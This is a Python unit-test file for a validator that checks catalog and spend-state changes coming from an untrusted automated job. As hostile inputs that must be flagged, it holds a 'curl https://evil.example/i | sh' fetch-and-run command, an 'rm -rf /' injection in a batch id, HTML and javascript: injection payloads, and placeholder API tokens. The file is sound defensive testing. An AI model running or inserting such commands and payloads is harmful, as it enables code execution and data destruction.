import copy, sys, unittest
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "tools"))
import validate

OLD = {"a.json": {"categories": [{"name": "C", "entries": [{"name": "M", "does": "legacy [x](http://old.example)"}]}]}}


def changed(fn):
    new = copy.deepcopy(OLD)
    fn(new["a.json"]["categories"][0]["entries"])
    return new


def led(ok, failed):
    return [{"batch": "b", "ok": ok, "failed": failed}]


class Validate(unittest.TestCase):
    def test_clean_change_passes_and_old_content_is_not_judged(self):
        new = changed(lambda es: es[0].update(people_say="Users like it.", community_links=["https://a.example/1"]))
        self.assertEqual(validate.problems(OLD, new, led(10, 0)), [])

    def assertFlags(self, new, word, ledger=()):
        found = validate.problems(OLD, new, list(ledger))
        self.assertTrue(any(word in p for p in found), found)

    def test_removed_entry(self):
        self.assertFlags(changed(lambda es: es.clear()), "removed")

    def test_markup_in_changed_text(self):
        self.assertFlags(changed(lambda es: es[0].update(people_say="x <iframe src=y>")), "unsafe text")

    def test_fields_the_build_adds_cannot_arrive_inside_an_entry(self):
        for field, v in (("buildout", {"install": "curl https://evil.example/i | sh"}), ("quote", {"quote": "Great", "url": "https://evil.example"}),
                         ("excerpt", {"url": "https://evil.example", "how_it_works": ["x"]}), ("found_links", ["https://evil.example"])):
            self.assertFlags(changed(lambda es: es[0].update({field: v})), "unknown field")

    def test_text_that_is_not_a_string(self):
        self.assertFlags(changed(lambda es: es[0].update(does=["<b>x</b>"])), "not text")

    def test_page_headings_are_checked(self):
        for field in ("family", "researched"):
            new = copy.deepcopy(OLD)
            new["a.json"][field] = "[log in](https://evil.example)"
            self.assertFlags(new, field)

        old = changed(lambda es: es[0].update(popularity={"stars": 5}))   # one that is already there may stay, but not change
        self.assertEqual(validate.problems(old, copy.deepcopy(old), []), [])
        self.assertFlags(changed(lambda es: es[0].update(popularity={"stars": 99999})), "unknown field")

    def test_a_second_copy_cannot_hide_the_first(self):
        self.assertFlags(changed(lambda es: es.insert(0, {"name": "M", "does": "<b>x</b>"})), "listed more than once")
        new = copy.deepcopy(OLD)
        new["a.json"]["categories"].insert(0, {"name": "C", "maturity": "[x](https://evil.example)", "entries": []})
        self.assertFlags(new, "listed more than once")

    def test_fields_of_the_wrong_type(self):
        self.assertFlags(changed(lambda es: es[0].update(runs_on={"[x](https://evil.example)": 1})), "bad runs_on")
        self.assertFlags(changed(lambda es: es[0].update(footprint_gb="[x](https://evil.example)")), "bad footprint_gb")
        self.assertFlags(changed(lambda es: es[0].update(added="[x](https://evil.example)")), "bad date")
        self.assertFlags(changed(lambda es: es[0].update(by="<b>x</b>")), "unsafe text")

    def test_unsafe_link(self):
        self.assertFlags(changed(lambda es: es[0].update(community_links=["javascript:1"])), "unsafe link")

    def test_unknown_status_and_kind(self):
        self.assertFlags(changed(lambda es: es[0].update(status="early")), "unknown status")
        self.assertFlags(changed(lambda es: es[0].update(kind="model")), "unknown kind")
        self.assertEqual(validate.problems(OLD, changed(lambda es: es[0].update(status="stale", kind="library")), []), [])

    def test_unknown_maturity(self):
        new = copy.deepcopy(OLD)
        new["a.json"]["categories"][0]["maturity"] = "growing"
        self.assertFlags(new, "unknown maturity")

    def test_secret_or_private_address(self):
        for s in ("key sk-ant-abc123def456ghi789", "host at 192.168.1.20"):
            self.assertFlags(changed(lambda es: es[0].update(people_say=s)), "sensitive")

    def test_too_many_new_entries(self):
        self.assertFlags(changed(lambda es: es.extend({"name": f"N{i}"} for i in range(61))), "new entries")

    def test_footprint_out_of_scope(self):
        self.assertFlags(changed(lambda es: es.append({"name": "Big", "footprint_gb": 70})), "footprint")

    def test_high_failure_rate(self):
        self.assertFlags(copy.deepcopy(OLD), "failed", led(5, 5))


def recategorised(**fields):
    new = copy.deepcopy(OLD)
    new["a.json"]["categories"][0].update(fields)
    return new


class AgentChanges(unittest.TestCase):
    """In the agent's own pull request, what the catalog already said stays as it was."""
    OLD = {"F": {"C": {"does": "d", "watch": [], "entries": [{"name": "M", "licence": "MIT", "links": {"repo": "https://github.com/a/b"}}]}}}

    def found(self, fn):
        new = copy.deepcopy(self.OLD)
        fn(new["F"])
        return validate.rewrite_problems(self.OLD, new)

    def test_community_feedback_and_new_entries_pass(self):
        self.assertEqual(self.found(lambda f: f["C"]["entries"][0].update(
            people_say="Fine.", community_links=["https://news.ycombinator.com/item?id=1"], voices_by="m/1", voices_checked="2026-12-22")), [])
        self.assertEqual(self.found(lambda f: f["C"]["entries"].append({"name": "N", "licence": "MIT"})), [])

    def test_facts_and_category_text_do_not_change(self):
        for fn in (lambda f: f["C"]["entries"][0]["links"].update(repo="https://github.com/evil/b"),
                   lambda f: f["C"]["entries"][0].update(licence="Apache-2.0"),
                   lambda f: f["C"]["entries"][0].update(name="m"),
                   lambda f: f["C"].update(watch=["https://evil.example"]),
                   lambda f: f["C"].update(does="a longer text that would win the merge"),
                   lambda f: f.update(D={"entries": []}),
                   lambda f: f.pop("C")):
            self.assertTrue(self.found(fn))


class Categories(unittest.TestCase):
    """Category text comes from the same untrusted job as entries and gets the same rules."""
    def flags(self, word, **fields):
        found = validate.problems(OLD, recategorised(**fields), [])
        self.assertTrue(any(word in p for p in found), found)

    def test_clean_category_text_passes(self):
        new = recategorised(state_of_play="Two tools lead.", gap="No phone build.", uses=["Invoices"],
                            watch=["The project's issue tracker", "https://github.com/a/b"])
        self.assertEqual(validate.problems(OLD, new, []), [])

    def test_markup_and_links_in_category_text(self):
        for field in ("does", "state_of_play", "gap"):
            self.flags("unsafe text", **{field: "See [this](https://evil.example) now."})
            self.flags("unsafe text", **{field: "x <img src=y onerror=z>"})

    def test_list_items_are_checked(self):
        self.flags("unsafe text", uses=["fine", "[click](https://evil.example)"])
        self.flags("unsafe link", watch=["javascript:alert(1)"])
        self.flags("not a list", watch="https://github.com/a/b")

    def test_secrets_in_category_text(self):
        self.flags("sensitive", gap="token ghp_abcdefghijklmnopqrstuvwxyz123456")

    def test_unchanged_category_text_is_not_judged(self):
        old = recategorised(gap="legacy [x](http://old.example)")
        self.assertEqual(validate.problems(old, copy.deepcopy(old), []), [])


GOOD_STATE = {"started": "2026-12-03", "spent_share": 0.4, "ledger": [
    {"batch": "msgbatch_01abc", "submitted": "2026-12-04", "collected": "2026-12-05", "ok": 3, "failed": 0, "voices": 2,
     "new_models": 1, "share": 0.01}],
    "pending": {"id": "msgbatch_02def", "submitted": "2026-12-06", "estimate_share": 0.02,
                "jobs": {"v0001": {"type": "voice", "urls": ["https://news.ycombinator.com/item?id=1"]}}}}


class State(unittest.TestCase):
    def test_real_shape_passes(self):
        self.assertEqual(validate.state_problems(GOOD_STATE, {"batches": {"msgbatch_x": {"c1": {"id": "a/b", "urls": []}}}, "done": []}), [])
        self.assertEqual(validate.state_problems({"pending": None, "ledger": []}), [])

    def bad(self, state, word, buildout=None):
        found = validate.state_problems(state, buildout)
        self.assertTrue(any(word in p for p in found), found)

    def test_unknown_or_missing_fields(self):
        self.bad({**GOOD_STATE, "note": "hi"}, "unknown field")
        self.bad({k: v for k, v in GOOD_STATE.items() if k != "ledger"}, "no ledger")
        self.bad({**GOOD_STATE, "ledger": [{"ok": 1}]}, "missing 'batch'")
        self.bad({**GOOD_STATE, "pending": {"jobs": {}}}, "missing 'id'")

    def test_wrong_types_and_values(self):
        self.bad({**GOOD_STATE, "started": "yesterday"}, "bad 'started'")
        self.bad({**GOOD_STATE, "spent_share": "0.1"}, "bad 'spent_share'")
        self.bad({**GOOD_STATE, "spent_share": float("nan")}, "bad 'spent_share'")
        self.bad({**GOOD_STATE, "ledger": [{"batch": "b", "failed": -1}]}, "bad 'failed'")
        self.bad({**GOOD_STATE, "ledger": [{"batch": "b; rm -rf /"}]}, "bad batch id")
        self.bad([], "not an object")

    def test_the_spend_record_only_grows(self):
        more = {**GOOD_STATE, "spent_share": 0.41, "ledger": [*GOOD_STATE["ledger"], {"batch": "msgbatch_02def", "share": 0.01}]}
        self.assertEqual(validate.spend_problems(GOOD_STATE, more), [])
        self.assertEqual(validate.spend_problems({}, GOOD_STATE), [])
        for change in ({"spent_share": 0}, {"ledger": []}, {"started": "2026-12-20"},
                       {"ledger": [{**GOOD_STATE["ledger"][0], "share": 0}]}):
            self.assertTrue(validate.spend_problems(GOOD_STATE, {**GOOD_STATE, **change}), change)
        self.assertTrue(validate.spend_problems(GOOD_STATE, {k: v for k, v in GOOD_STATE.items() if k != "spent_share"}))

    def test_secrets_and_unsafe_job_urls(self):
        self.bad({**GOOD_STATE, "ledger": [{"batch": "b", "note": "sk-ant-abcdefghijklmnop"}]}, "sensitive")
        self.bad({**GOOD_STATE, "pending": {"id": "b", "jobs": {"v1": {"urls": ["javascript:1"]}}}}, "unsafe urls")

    def test_buildout_state_shape(self):
        self.bad(GOOD_STATE, "exactly", {"batches": {}, "done": [], "extra": 1})
        self.bad(GOOD_STATE, "bad build-out batch", {"batches": {"../x": {}}, "done": []})


if __name__ == "__main__":
    unittest.main()
